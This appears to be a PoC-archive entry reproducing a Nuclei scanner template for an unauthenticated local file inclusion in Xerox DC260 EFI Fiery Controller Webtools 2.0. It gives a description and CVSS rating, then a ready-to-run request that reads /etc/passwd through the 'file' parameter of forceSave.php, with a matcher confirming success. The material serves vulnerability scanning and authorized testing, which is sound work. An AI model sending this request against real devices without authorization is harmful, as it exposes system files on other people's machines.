---
title: 'xerox-efi-lfi: Xerox DC260 EFI Fiery Controller Webtools 2.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Xerox DC260 EFI Fiery Controller Webtools
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/xerox-efi-lfi.yaml
biupoc_url: https://poc.biu.life/ti/8MzNMrgsI6EH6QhnjFyqN4I0ky66mGSjFkWIgCiMt_D5luAT_cKJLDh48m84tfkKR4RtRsDnktZfo1FY2FJ8tdYpz7bY8sAQku8cfkzu6CgAf6CHsIlSEYTg99Lf2pU3YpmV-NSWOg
references:
- https://www.exploit-db.com/exploits/43398
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2017-5447.php
---

# xerox-efi-lfi: Xerox DC260 EFI Fiery Controller Webtools 2.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8MzNMrgsI6EH6QhnjFyqN4I0ky66mGSjFkWIgCiMt_D5luAT_cKJLDh48m84tfkKR4RtRsDnktZfo1FY2FJ8tdYpz7bY8sAQku8cfkzu6CgAf6CHsIlSEYTg99Lf2pU3YpmV-NSWOg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Xerox DC260 EFI Fiery Controller Webtools
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Xerox DC260 EFI Fiery Controller Webtools 2.0 is vulnerable to local file inclusion because input passed thru the 'file' GET parameter in 'forceSave.php' script is not properly sanitized before being used to read files. This can be exploited by an unauthenticated attacker to read arbitrary files on the affected system.

## PoC

```yaml
id: xerox-efi-lfi

info:
  name: Xerox DC260 EFI Fiery Controller Webtools 2.0 - Local File Inclusion
  author: gy741
  severity: high
  description: Xerox DC260 EFI Fiery Controller Webtools 2.0 is vulnerable to local file inclusion because input passed thru the 'file' GET parameter in 'forceSave.php' script is not properly sanitized before being used to read files. This can be exploited by an unauthenticated attacker to read arbitrary files on the affected system.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2017-5447.php
    - https://packetstormsecurity.com/files/145570
    - https://www.exploit-db.com/exploits/43398/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: iot,xerox,disclosure,lfi,packetstorm,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wt3/forceSave.php?file=/etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 490a00463044022008b9dccf6e67985cec74f961c27f480bde6e053f6211d3db7e8f94098a6fc77802203fe2f5b8cdd9f5b228d9f535c6386a68a2db3dd0a57e83f509c6b2860169eb9b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xerox-efi-lfi-xerox-dc260-efi-fiery-controller-webtools-2-0-local-file-inclusion.yaml`](../../pocs/2025/2025_xerox-efi-lfi-xerox-dc260-efi-fiery-controller-webtools-2-0-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/xerox-efi-lfi.yaml
- https://www.exploit-db.com/exploits/43398
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2017-5447.php
